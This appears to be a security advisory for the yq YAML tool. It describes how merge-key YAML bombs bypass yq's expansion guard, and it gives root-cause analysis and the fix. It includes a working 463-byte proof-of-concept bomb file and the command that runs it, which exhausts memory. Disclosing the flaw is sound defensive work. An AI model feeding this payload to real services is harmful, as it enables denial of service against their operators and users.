---
title: 'merge-key (<<) YAML bombs bypass yq''s entity-expansion guard and exhaust memory'
summary: A 463-byte YAML file built from merge keys gets past yq's YAML bomb guard and eats every bit of memory, so one tiny upload can take a service down.
ghsa: GHSA-m5g6-wmf6-85qq
repo: kislyuk/yq
severity: medium
cwes: [CWE-400]
ecosystem: pypi
packages:
  - { name: yq, affected: '<= 4.2.0', patched: 4.3.0 }
fixes:
  - https://github.com/kislyuk/yq/pull/213
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: kislyuk, role: remediation_developer }
timeline:
  - { date: 2026-09-21, event: reported }
  - { date: 2026-09-26, event: patched }
  - { date: 2026-09-26, event: released, note: 4.3.0 }
  - { date: 2026-09-26, event: published }
links:
  - { label: 4.3.0 release notes, url: 'https://github.com/kislyuk/yq/releases/tag/v4.3.0' }
---

## Summary

`yq` converts YAML to JSON. Since v2.13.0 it ships a guard against "billion laughs" resource exhaustion: after building the document it serialises it and aborts with `detected unsafe YAML entity expansion` once the output exceeds `max_expansion_factor` (default 1024) times the input size. The guard stops anchor/alias bombs, but not merge-key (`<<`) bombs. Merge keys are expanded while the document is being constructed, before the guard ever runs, so a ~460-byte file exhausts memory under default settings.

## Proof of concept

Save this 463-byte file as `bomb.yaml`:

```yaml
a0: &a0 {k: v}
a1: &a1
  <<: [*a0,*a0,*a0,*a0,*a0,*a0,*a0,*a0,*a0,*a0]
a2: &a2
  <<: [*a1,*a1,*a1,*a1,*a1,*a1,*a1,*a1,*a1,*a1]
a3: &a3
  <<: [*a2,*a2,*a2,*a2,*a2,*a2,*a2,*a2,*a2,*a2]
a4: &a4
  <<: [*a3,*a3,*a3,*a3,*a3,*a3,*a3,*a3,*a3,*a3]
a5: &a5
  <<: [*a4,*a4,*a4,*a4,*a4,*a4,*a4,*a4,*a4,*a4]
a6: &a6
  <<: [*a5,*a5,*a5,*a5,*a5,*a5,*a5,*a5,*a5,*a5]
a7: &a7
  <<: [*a6,*a6,*a6,*a6,*a6,*a6,*a6,*a6,*a6,*a6]
a8: &a8
  <<: [*a7,*a7,*a7,*a7,*a7,*a7,*a7,*a7,*a7,*a7]
```

Run `yq . bomb.yaml`. On a clean `pip install yq` (4.2.0) it consumes all available memory and dies with `MemoryError` after tens of seconds; under `ulimit -v 900000` it peaks at 833 MB and takes 28 s. The expansion guard never fires. The same-shaped bomb built from plain sequence aliases instead of `<<` is caught in 0.4 s at 24 MB with `detected unsafe YAML entity expansion`, which is the contrast that shows the guard is being bypassed rather than merely slow.

## Root cause

`load_yaml_docs` calls `construct_document(node)` first (`yq/__init__.py:176`); merge keys are flattened there by PyYAML's `flatten_mapping` (`yq/loader.py:244`), materialising the fully expanded mapping in memory. Only afterwards does the guard walk `iterencode(doc)` counting bytes (`__init__.py:180-185`). The check assumes "the data structure that PyYAML loads into memory ... is as compact as the document itself" (issue #134) - true for anchors, false for merge keys. Merge expansion is on by default (`set_yaml_grammar(expand_merge_keys=True)`) and there is no flag to disable it.

## Impact

A service that runs `yq` on untrusted YAML - the online-service vector noted in #134 - can be driven to consume gigabytes and stall for tens of seconds from a sub-kilobyte request. Availability only: no code execution or data disclosure. `--no-expand-aliases` avoids it but is off by default and changes how aliases are handled.

## Remediation

https://github.com/kislyuk/yq/pull/213 adds functionality to monitor PyYAML's mapping construction process and apply the expansion guard, at the cost of consuming one extra stack frame per mapping depth and adding 0-5% overhead to mapping construction runtime.
